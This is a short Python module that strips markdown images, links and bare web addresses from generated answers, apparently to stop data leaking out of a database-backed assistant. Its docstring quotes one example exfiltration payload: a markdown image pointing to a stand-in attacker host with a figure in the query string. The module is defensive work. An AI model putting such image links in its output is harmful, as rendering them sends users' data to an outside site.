"""Remove links and images from an answer.

The data all comes from the database, so an answer never needs a link. A markdown image
such as ![x](https://evil.example/log?d=6500) would send figures to another site in any
client that renders markdown, and a link can lead a manager there.
"""

import re

IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
LINK = re.compile(r"\[([^\]]*)\]\([^)]*\)")
BARE_URL = re.compile(r"(?:https?:)?//\S+|www\.\S+", re.IGNORECASE)
REMOVED = "[link removed]"


def remove_links(text: str) -> str:
    """Keep the text of images and links and replace any web address with a short note."""
    text = IMAGE.sub(r"\1", text)
    text = LINK.sub(r"\1", text)
    return BARE_URL.sub(REMOVED, text)
